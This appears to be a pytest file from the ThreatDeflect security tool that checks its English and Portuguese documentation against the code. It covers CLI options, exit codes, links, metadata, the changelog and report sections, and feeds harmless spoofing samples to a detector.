        counts = re.findall(r"\| (\d+) (?:rules|regras):", _read_text(DOCS_DIR / page))
        assert counts == [str(len(_rules_config()["rules"]))]


CLI_PAGES = ["cli-reference.en.md", "cli-reference.pt.md"]
CLI_SOURCE = REPO_ROOT / "threatdeflect" / "cli" / "main.py"
EXIT_CODE_HEADINGS = {"cli-reference.en.md": "## Exit Codes", "cli-reference.pt.md": "## Códigos de saída"}


def _cli_module() -> Any:
    return importlib.import_module("threatdeflect.cli.main")


def _cli_commands() -> Dict[str, Any]:
    return dict(typer.main.get_command(_cli_module().app).commands)


def _option_names(command: Any) -> List[str]:
    return [name for parameter in command.params if parameter.param_type_name == "option" for name in parameter.opts]


def _page_section(page: str, heading: str) -> str:
    text = _read_text(DOCS_DIR / page)
    start = text.index(f"\n{heading}\n") + 1
    following = re.search(r"(?m)^## ", text[start + len(heading):])
    return text[start:start + len(heading) + following.start()] if following else text[start:]


def _cli_exit_codes() -> List[str]:
    source = _read_text(CLI_SOURCE)
    codes = set(re.findall(r"typer\.Exit\(code=(\d+)\)", source))
    codes.update(re.findall(r"(?m)^INTERRUPTED_EXIT_CODE = (\d+)$", source))
    return sorted(codes | {"0"}, key=int)


class TestCliReferenceDocumentation:

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_every_exit_code_has_a_row(self, page: str) -> None:
        section = _page_section(page, EXIT_CODE_HEADINGS[page])
        codes = _cli_exit_codes()
        assert {"0", "1", "2", "130"} <= set(codes)
        assert [code for code in codes if f"| `{code}` |" not in section] == []
        assert sorted(re.findall(r"(?m)^\| `(\d+)` \|", section), key=int) == codes

    @pytest.mark.parametrize("page", CLI_PAGES)
    @pytest.mark.parametrize("command", ["ioc", "file", "repo"])
    def test_every_option_of_a_command_is_documented(self, page: str, command: str) -> None:
        section = _page_section(page, f"## `threatdeflect {command}`")
        options = _option_names(_cli_commands()[command])
        assert options
        assert [name for name in options if f"`{name}`" not in section] == []

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_no_repo_option_is_documented_without_existing(self, page: str) -> None:
        section = _page_section(page, "## `threatdeflect repo`")
        known = set(_option_names(_cli_commands()["repo"]))
        documented = set(re.findall(r"(?m)^\| ((?:`-[^`]+`(?:, )?)+) \|", section))
        names = {name for cell in documented for name in re.findall(r"`(-[^`]+)`", cell)}
        assert names
        assert names - known == set()

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_every_fail_on_level_is_documented(self, page: str) -> None:
        section = _page_section(page, "## `threatdeflect repo`")
        levels = [*_cli_module().FAIL_ON_LEVELS, "none"]
        assert [level for level in levels if f"`{level}`" not in section] == []

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_every_config_subcommand_and_option_is_documented(self, page: str) -> None:
        section = _page_section(page, "## `threatdeflect config`")
        subcommands = dict(_cli_commands()["config"].commands)
        assert subcommands
        assert [name for name in subcommands if f"`config {name}" not in section] == []
        options = [name for command in subcommands.values() for name in _option_names(command)]
        assert [name for name in options if f"`{name}`" not in section] == []

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_every_service_and_its_variable_are_documented(self, page: str) -> None:
        section = _page_section(page, "## `threatdeflect config`")
        services = _cli_module().KEYRING_MAP
        assert [name for name in services if f"`{name}`" not in section] == []
        variables = [secret_env_name(key_name) for key_name in services.values()]
        assert [name for name in variables if f"`{name}`" not in section] == []

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_global_options_are_documented(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        options = _option_names(typer.main.get_command(_cli_module().app))
        assert "--version" in options
        assert [name for name in options if f"`{name}`" not in text] == []

    @pytest.mark.parametrize("page", CLI_PAGES)
    def test_log_path_example_is_inside_the_home_folder(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert "/var/log" not in text
        assert "config set-log-path ~/" in text


DOC_PAGES = sorted(path.name for path in DOCS_DIR.glob("*.md"))
DOC_LINK = re.compile(r"(?<!!)\[[^\]]+\]\(([^)\s]+)\)")
DOC_HEADING = re.compile(r"^#{1,6}\s+(.+?)\s*$")


def _heading_slug(title: str) -> str:
    plain = unicodedata.normalize("NFKD", re.sub(r"[`*]", "", title)).encode("ascii", "ignore").decode("ascii")
    return re.sub(r"[-\s]+", "-", re.sub(r"[^\w\s-]", "", plain).strip().lower())


def _page_anchors(page: str) -> List[str]:
    anchors: List[str] = []
    fenced = False
    for line in _read_text(DOCS_DIR / page).splitlines():
        if line.strip().startswith("```"):
            fenced = not fenced
            continue
        heading = None if fenced else DOC_HEADING.match(line)
        if heading:
            anchors.append(_heading_slug(heading.group(1)))
    return anchors


def _page_links(page: str) -> List[str]:
    prose = re.sub(r"(?s)```.*?```", "", _read_text(DOCS_DIR / page))
    return [target for target in DOC_LINK.findall(prose) if not re.match(r"[a-z]+:", target)]


class TestDocumentationLinks:

    def test_every_page_exists_in_both_languages(self) -> None:
        names = {name.rsplit(".", 2)[0] for name in DOC_PAGES}
        assert names
        assert [name for name in sorted(names) for lang in ("en", "pt") if f"{name}.{lang}.md" not in DOC_PAGES] == []

    @pytest.mark.parametrize("page", DOC_PAGES)
    def test_internal_links_point_to_existing_sections(self, page: str) -> None:
        language = page.rsplit(".", 2)[1]
        broken: List[str] = []
        for target in _page_links(page):
            file_name, _, fragment = target.partition("#")
            linked = f"{file_name.removesuffix('.md')}.{language}.md" if file_name else page
            if linked not in DOC_PAGES or (fragment and fragment not in _page_anchors(linked)):
                broken.append(target)
        assert broken == []

    @pytest.mark.parametrize("name", sorted({name.rsplit(".", 2)[0] for name in DOC_PAGES}))
    def test_both_languages_have_the_same_structure(self, name: str) -> None:
        shapes = []
        for language in ("en", "pt"):
            text = _read_text(DOCS_DIR / f"{name}.{language}.md")
            fenced = len(re.findall(r"(?m)^\s*```", text))
            levels = [len(m.group(1)) for m in re.finditer(r"(?m)^(#{1,6})\s", re.sub(r"(?s)```.*?```", "", text))]
            shapes.append((levels, fenced, len(re.findall(r"(?m)^\|", text))))
        assert shapes[0] == shapes[1]


LANGUAGE_DIR = REPO_ROOT / "threatdeflect" / "assets" / "lang"
API_PAGES = [("api-configuration.en.md", "en_us.json"), ("api-configuration.pt.md", "pt_br.json")]


def _interface_labels(language_file: str) -> Dict[str, str]:
    return json.loads(_read_text(LANGUAGE_DIR / language_file))


class TestApiConfigurationDocumentation:

    @pytest.mark.parametrize("page,language_file", API_PAGES)
    def test_cache_section_matches_the_application(self, page: str, language_file: str) -> None:
        section = _page_section(page, "## Cache")
        assert f"**{_interface_labels(language_file)['clear_cache_button']}**" in section
        assert "config reset" in section
        for location in ("%APPDATA%", "Library/Application Support/ThreatDeflect", "~/.config/ThreatDeflect"):
            assert f"{location}" in section
        assert "execut" not in section.lower()

    @pytest.mark.parametrize("page,language_file", API_PAGES)
    def test_keys_are_saved_with_the_dialog_button(self, page: str, language_file: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert f"**{_interface_labels(language_file)['save_close_button']}**" in text
        assert "saved automatically" not in text
        assert "salvas automaticamente" not in text

    @pytest.mark.parametrize("page,language_file", API_PAGES)
    def test_abuse_ch_services_are_documented_as_needing_a_key(self, page: str, language_file: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert "Auth-Key" in text
        assert "No authentication required" not in text
        assert "Não requer autenticação" not in text

    @pytest.mark.parametrize("page,language_file", API_PAGES)
    def test_environment_variables_are_offered_not_denied(self, page: str, language_file: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert "THREATDEFLECT_" in text
        assert "or environment variables" not in text
        assert "ou variáveis de ambiente" not in text

    def test_english_page_has_no_portuguese_placeholders(self) -> None:
        text = _read_text(DOCS_DIR / "api-configuration.en.md")
        assert "SUA_CHAVE" not in text
        assert "SEU_TOKEN" not in text


AI_PAGES = ["ai-integration.en.md", "ai-integration.pt.md"]


def _local_ai_hosts() -> Set[str]:
    return set(importlib.import_module("threatdeflect.api.api_client").ApiClient._ALLOWED_AI_HOSTS)


class TestLocalAiDocumentation:

    @pytest.mark.parametrize("page", AI_PAGES)
    def test_endpoint_examples_are_accepted_by_the_client(self, page: str) -> None:
        endpoints = re.findall(r"config set-ollama (\S+)", _read_text(DOCS_DIR / page))
        assert endpoints
        hosts = {urlparse(endpoint).hostname for endpoint in endpoints}
        assert hosts <= _local_ai_hosts()

    @pytest.mark.parametrize("page", AI_PAGES)
    def test_every_accepted_host_is_named(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert [host for host in sorted(_local_ai_hosts()) if f"`{host}`" not in text] == []

    @pytest.mark.parametrize("page", AI_PAGES)
    def test_summary_is_not_promised_inside_every_workbook(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert "automatically included" not in text
        assert "incluído automaticamente" not in text
        assert "Resumo Executivo" in text


KEY_SETUP_PAGES = [
    f"{name}.{language}.md" for name in ("cli-reference", "installation", "api-configuration") for language in ("en", "pt")
]


class TestApiKeyEntryDocumentation:

    @pytest.mark.parametrize("page", KEY_SETUP_PAGES)
    def test_examples_do_not_pass_the_key_on_the_command_line(self, page: str) -> None:
        services = "|".join(_cli_module().KEYRING_MAP)
        text = _read_text(DOCS_DIR / page)
        assert re.findall(rf"config set (?:{services})\b", text)
        assert re.findall(rf"config set (?:{services})[ \t]+[^\s`|]+", text) == []

    @pytest.mark.parametrize("page", ["cli-reference.en.md", "cli-reference.pt.md"])
    def test_reference_explains_the_hidden_prompt(self, page: str) -> None:
        section = _page_section(page, "## `threatdeflect config`")
        assert "[KEY]" in section or "[CHAVE]" in section
        assert "hidden" in section or "oculta" in section


class TestRootConfigurationGuide:

    def test_root_guide_only_points_to_the_maintained_pages(self) -> None:
        text = _read_text(REPO_ROOT / "config.md")
        targets = re.findall(r"\]\(([^)]+)\)", text)
        assert targets
        assert [target for target in targets if not (REPO_ROOT / target).is_file()] == []
        assert len(text.splitlines()) <= 15
        for stale in ("set-ollama", "outra máquina", "2 repositórios", "chabuse"):
            assert stale not in text


CONTRIBUTING_GUIDES = [REPO_ROOT / "CONTRIBUTING.md", DOCS_DIR / "contributing.en.md", DOCS_DIR / "contributing.pt.md"]


def _project_metadata() -> Dict[str, Any]:
    return tomllib.loads(_read_text(REPO_ROOT / "pyproject.toml"))["project"]


def _lock_command() -> str:
    header = _read_text(REPO_ROOT / "requirements.lock").splitlines()[1]
    return header.lstrip("# ").strip()


class TestContributingGuides:

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_licence_is_the_one_of_the_project(self, guide: Path) -> None:
        text = _read_text(guide)
        assert "GNU GENERAL PUBLIC LICENSE" in _read_text(REPO_ROOT / "LICENSE")
        assert "GPLv3" in text
        assert "MIT" not in text

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_python_version_is_the_one_the_package_requires(self, guide: Path) -> None:
        minimum = _project_metadata()["requires-python"].removeprefix(">=")
        text = _read_text(guide)
        assert f"Python {minimum}+" in text
        assert "Python 3.8" not in text

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_rule_format_is_the_one_of_the_rules_file(self, guide: Path) -> None:
        text = _read_text(guide)
        keys = {key for rule in _rules_config()["rules"] for key in rule}
        assert keys <= {"id", "pattern", "kind"}
        assert "`severity_map`" in text
        assert "`recommendation`" not in text
        assert "`description`" not in text

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_pull_requests_target_the_development_branch(self, guide: Path) -> None:
        triggers = _workflow_triggers(_load_workflow("validate-author.yml"))
        assert "dev" in str(triggers)
        assert "`dev`" in _read_text(guide)

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_lock_file_command_is_the_one_that_generated_it(self, guide: Path) -> None:
        command = _lock_command()
        assert command.startswith("uv pip compile")
        assert command in _read_text(guide)

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_project_layout_names_the_engine_crate(self, guide: Path) -> None:
        text = _read_text(guide)
        for directory in ("threatdeflect-core/", "rust_core/", "tests/"):
            assert (REPO_ROOT / directory).is_dir()
            assert directory in text

    @pytest.mark.parametrize("guide", CONTRIBUTING_GUIDES, ids=lambda path: path.name)
    def test_release_procedure_names_the_version_file(self, guide: Path) -> None:
        text = _read_text(guide)
        assert "pyproject.toml" in text
        assert "vX.Y.Z" in text


def _requirement_ranges(requirements: List[Requirement]) -> Dict[str, str]:
    return {canonicalize_name(requirement.name): str(requirement.specifier) for requirement in requirements}


class TestPackageMetadata:

    def test_dependency_ranges_equal_the_requirements_file(self) -> None:
        declared = [Requirement(line) for line in _project_metadata()["dependencies"]]
        expected = _requirement_ranges(_declared_requirements("requirements.txt"))
        assert expected
        assert _requirement_ranges(declared) == expected
        assert [requirement.name for requirement in declared if requirement.extras] == []

    def test_pdf_library_has_the_lower_bound_the_reports_need(self) -> None:
        ranges = _requirement_ranges([Requirement(line) for line in _project_metadata()["dependencies"]])
        assert ranges["reportlab"] == str(Requirement("reportlab>=4.4,<5").specifier)

    def test_licence_readme_and_links_are_declared(self) -> None:
        project = _project_metadata()
        assert "GPL-3.0" in str(project["license"])
        assert (REPO_ROOT / project["readme"]).is_file()
        assert any("GNU General Public License v3" in entry for entry in project["classifiers"])
        assert {"Homepage", "Documentation", "Repository", "Issues"} <= set(project["urls"])
        assert all(link.startswith("https://") for link in project["urls"].values())

    def test_python_classifiers_respect_the_minimum_version(self) -> None:
        project = _project_metadata()
        minimum = tuple(int(part) for part in project["requires-python"].removeprefix(">=").split("."))
        versions = re.findall(r"Programming Language :: Python :: (\d+)\.(\d+)", "\n".join(project["classifiers"]))
        assert versions
        assert all((int(major), int(minor)) >= minimum for major, minor in versions)


CRATE_README = CORE_CRATE_DIR / "README.md"


class TestCrateReadme:

    def test_dependency_snippet_never_names_another_crate_version(self) -> None:
        version = _cargo_manifest("threatdeflect-core")["package"]["version"]
        assert _pinned_core_versions(_read_text(CRATE_README)) in ([], [".".join(version.split(".")[:2])])

    def test_example_does_not_use_a_published_sample_key(self) -> None:
        assert "AKIA" + "IOSFODNN7" not in _read_text(CRATE_README)

    def test_architecture_lists_every_source_file(self) -> None:
        text = _read_text(CRATE_README)
        sources = sorted(path.name for path in (CORE_CRATE_DIR / "src").glob("*.rs"))
        assert sources
        assert [name for name in sources if f"  {name} " not in text] == []

    def test_scoring_table_does_not_describe_removed_behaviour(self) -> None:
        text = _read_text(CRATE_README)
        for stale in ("forced to 5%", "+10%", "-20%", "walkdir", "No heap allocation", "cloning and traversal"):
            assert stale not in text

    def test_context_multipliers_match_the_engine(self) -> None:
        source = _read_text(CORE_CRATE_DIR / "src" / "types.rs")
        multipliers = dict(re.findall(r"Self::(\w+) => (\d\.\d+),", source))
        assert set(multipliers) == {"Production", "Test", "Example", "Template", "Documentation"}
        text = _read_text(CRATE_README)
        assert [value for value in multipliers.values() if f"x{float(value):g}" not in text and f"x{value}" not in text] == []

    def test_links_do_not_point_to_files_missing_from_the_crate(self) -> None:
        targets = re.findall(r"\]\(([^)\s]+)\)", _read_text(CRATE_README))
        relative = [target for target in targets if not target.startswith("https://")]
        assert [target for target in relative if not (CORE_CRATE_DIR / target).exists()] == []

    def test_every_rust_snippet_is_a_complete_program(self) -> None:
        snippets = re.findall(r"(?s)```rust\n(.*?)```", _read_text(CRATE_README))
        assert snippets
        assert [snippet for snippet in snippets if "use threatdeflect_core::" not in snippet] == []


SPDX_LICENCE = "GPL-3.0-only"


class TestCargoPackageMetadata:

    @pytest.mark.parametrize("directory", ["threatdeflect-core", "rust_core"])
    def test_licence_identifier_is_current_and_matches_the_package(self, directory: str) -> None:
        package = _cargo_manifest(directory)["package"]
        assert package["license"] == SPDX_LICENCE
        assert SPDX_LICENCE in str(_project_metadata()["license"])

    @pytest.mark.parametrize("directory", ["threatdeflect-core", "rust_core"])
    def test_minimum_rust_version_is_declared(self, directory: str) -> None:
        declared = _cargo_manifest(directory)["package"]["rust-version"]
        assert re.fullmatch(r"1\.\d+", declared)
        assert int(declared.split(".")[1]) >= 88

    def test_published_crate_ships_the_licence_text_and_links(self) -> None:
        package = _cargo_manifest("threatdeflect-core")["package"]
        assert (CORE_CRATE_DIR / package["license-file"]).resolve() == (REPO_ROOT / "LICENSE").resolve()
        assert (CORE_CRATE_DIR / package["readme"]).is_file()
        for field in ("repository", "homepage", "documentation"):
            assert package[field].startswith("https://")

    def test_python_binding_crate_is_never_published(self) -> None:
        package = _cargo_manifest("rust_core")["package"]
        assert package["publish"] is False
        assert package["description"]

    @pytest.mark.parametrize("page", ["rust-engine.en.md", "rust-engine.pt.md", "installation.en.md", "installation.pt.md"])
    def test_guides_state_the_minimum_rust_version(self, page: str) -> None:
        declared = _cargo_manifest("threatdeflect-core")["package"]["rust-version"]
        assert f"Rust {declared}" in _read_text(DOCS_DIR / page)


CHANGELOG_ENTRY = re.compile(r"^## v(\d+)\.(\d+)\.(\d+)(?: \((\d{4}-\d{2}-\d{2})\))?$", re.MULTILINE)


def _changelog_entries(language: str) -> List[Tuple[Tuple[int, int, int], str]]:
    text = _read_text(DOCS_DIR / f"changelog.{language}.md")
    return [((int(major), int(minor), int(patch)), date) for major, minor, patch, date in CHANGELOG_ENTRY.findall(text)]


def _package_version_parts() -> Tuple[int, int, int]:
    major, minor, patch = (int(part) for part in _package_version().split("."))
    return major, minor, patch


class TestChangelog:

    @pytest.mark.parametrize("language", ["en", "pt"])
    def test_newest_entry_is_the_packaged_version(self, language: str) -> None:
        assert _changelog_entries(language)[0][0] == _package_version_parts()

    @pytest.mark.parametrize("language", ["en", "pt"])
    def test_entries_are_ordered_from_newest_to_oldest(self, language: str) -> None:
        versions = [version for version, _ in _changelog_entries(language)]
        assert versions == sorted(set(versions), reverse=True)

    def test_both_languages_list_the_same_versions_and_dates(self) -> None:
        assert _changelog_entries("en") == _changelog_entries("pt")

    @pytest.mark.parametrize("language", ["en", "pt"])
    def test_every_entry_from_the_current_major_has_a_date(self, language: str) -> None:
        current_major = _package_version_parts()[0]
        assert [version for version, date in _changelog_entries(language) if version[0] == current_major and not date] == []


GUI_PAGES = [("gui-guide.en.md", "en_us.json", "## Reports"), ("gui-guide.pt.md", "pt_br.json", "## Relatórios")]
REPORT_SOURCE = REPO_ROOT / "threatdeflect" / "core" / "report_generator.py"


def _report_module() -> Any:
    return importlib.import_module("threatdeflect.core.report_generator")


def _spoofing_alerts() -> Set[str]:
    samples = ["a" + chr(0x202E) + "b", "a" + chr(0x200B) + "b", "http://" + "xn--" + "e1afmkfd.com/"]
    return {str(detect_visual_spoofing(sample)) for sample in samples}


class TestGuiGuideDocumentation:

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_unreadable_repository_state_is_described(self, page: str, language_file: str, heading: str) -> None:
        text = _read_text(DOCS_DIR / page)
        assert _interface_labels(language_file)["results_unread_state"] in text

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_reports_section_names_every_worksheet(self, page: str, language_file: str, heading: str) -> None:
        sheets = re.findall(r'add_worksheet\("([^"]+)"\)', _read_text(REPORT_SOURCE))
        assert len(sheets) >= 10
        section = _page_section(page, heading)
        assert [sheet for sheet in sheets if f"`{sheet}`" not in section] == []

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_risk_score_bands_match_the_report(self, page: str, language_file: str, heading: str) -> None:
        section = _page_section(page, heading)
        for threshold, band in _report_module().RISK_BANDS:
            assert re.search(rf"\| [^|\n]*\b{threshold}\b[^|\n]* \| {band} \|", section), band

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_visual_spoofing_alerts_are_listed(self, page: str, language_file: str, heading: str) -> None:
        alerts = _spoofing_alerts()
        assert len(alerts) == 3
        section = _page_section(page, heading)
        assert [alert for alert in alerts if f"`{alert}`" not in section] == []

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_pdf_fallback_for_unsupported_characters_is_shown(self, page: str, language_file: str, heading: str) -> None:
        assert _report_module()._glyph_or_code(chr(0x6587), {}) in _page_section(page, heading)

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_paranoid_section_covers_folders_markers_and_caches(self, page: str, language_file: str, heading: str) -> None:
        text = _read_text(DOCS_DIR / page)
        for expected in ("`dist/`", "`vendor/`", "`node_modules/`", "`nosec`", ".threatdeflectignore", "rules-engine.md#"):
            assert expected in text, expected

    @pytest.mark.parametrize("page,language_file,heading", GUI_PAGES)
    def test_defanged_indicators_are_mentioned(self, page: str, language_file: str, heading: str) -> None:
        assert "hxxp://" in _read_text(DOCS_DIR / page)


PORTUGUESE_PAGES = sorted(path.name for path in DOCS_DIR.glob("*.pt.md"))
UNACCENTED_WORDS = re.compile(
    r"\b(nao|voce|sao|tambem|analise|analises|extraido|sensiveis|"
    r"e enviado|\w+cao|\w+coes|\w+aveis|\w+iveis)\b",
    re.IGNORECASE,
)


def _prose(page: str) -> str:
    text = re.sub(r"(?s)```.*?```", "", _read_text(DOCS_DIR / page))
    return re.sub(r"`[^`]*`|\]\([^)]*\)|https?://\S+", "", text)


class TestPortugueseText:

    @pytest.mark.parametrize("page", PORTUGUESE_PAGES)
    def test_common_words_keep_their_accents(self, page: str) -> None:
        assert sorted({match.group(0) for match in UNACCENTED_WORDS.finditer(_prose(page))}) == []

    @pytest.mark.parametrize("page", PORTUGUESE_PAGES)
    def test_prose_has_no_em_dash_and_names_the_engine_in_english(self, page: str) -> None:
        prose = _prose(page)
        assert chr(0x2014) not in prose
        assert re.search(r"(?i)\bmotor(es)?\b", prose) is None


def _pinned_release_tags(text: str) -> List[str]:
    return re.findall(r'threatdeflect-core\s*=\s*\{[^}]*\btag\s*=\s*"([^"]+)"', text)


class TestEngineReleasePin:

    @pytest.mark.parametrize("path", [CRATE_README, DOCS_DIR / "rust-engine.en.md", DOCS_DIR / "rust-engine.pt.md"])
    def test_git_dependency_points_to_the_packaged_release(self, path: Path) -> None:
        assert _pinned_release_tags(_read_text(path)) == ["v" + _package_version()]
